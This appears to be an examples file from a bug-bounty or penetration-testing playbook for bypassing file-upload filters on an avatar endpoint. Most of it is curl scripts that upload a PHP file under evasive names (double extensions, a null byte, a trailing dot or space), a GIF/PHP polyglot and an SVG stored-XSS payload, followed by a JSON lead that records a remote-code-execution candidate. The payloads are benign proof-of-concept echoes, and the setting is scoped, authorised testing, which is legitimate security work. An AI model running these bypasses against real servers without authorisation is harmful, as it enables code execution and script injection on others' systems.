# upload-bypass — Examples

Target `app.target.com` in scope; upload endpoint `POST /api/avatar`.

## Example 1 — Baseline + extension bypass

```bash
D=target.com
OUT=outputs/vulns/$D

# baseline benign upload
echo -n 'benign' > /tmp/benign.jpg
curl -s -b 'session=you' -F 'file=@/tmp/benign.jpg;type=image/jpeg' \
  "https://app.$D/api/avatar" -w '\n%{http_code}\n'

# extension bypass attempts (benign PHP echo payload)
echo '<?php echo "poc"; ?>' > /tmp/poc.php
for f in poc.php poc.php.jpg poc.phtml poc.PHP 'poc.php%00.jpg' 'poc.php.' 'poc.php '; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -b 'session=you' \
    -F "file=@/tmp/poc.php;filename=$f;type=image/jpeg" "https://app.$D/api/avatar")
  echo "$f -> $code"
done
```

## Example 2 — Polyglot + SVG stored XSS

```bash
# polyglot: valid GIF header + php payload
printf 'GIF89a<?php echo "poc"; ?>' > /tmp/poly.gif
curl -s -b 'session=you' -F 'file=@/tmp/poly.gif;type=image/gif' "https://app.$D/api/avatar"

# SVG stored XSS (if svg allowed and served inline)
cat > /tmp/xss.svg <<'EOF'
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
EOF
resp=$(curl -s -b 'session=you' -F 'file=@/tmp/xss.svg;type=image/svg+xml' "https://app.$D/api/avatar")
echo "$resp" | jq -r '.url'  # then open the returned URL in headless chromium + screenshot
```

## Example 3 — Lead entry

```json
{ "endpoint": "https://app.target.com/api/avatar", "filter": "extension-blacklist",
  "bypass": "double-extension .php.jpg + content-type spoof",
  "impact": "rce-candidate (benign echo served)", "proof": "uploaded file reachable at /uploads/poc.php.jpg, executes on Apache per tech-fingerprint",
  "severity_hint": "critical (verify execution before reporting)" }
```

Log to `upload-leads.json` + `notes/session-<date>.md`.
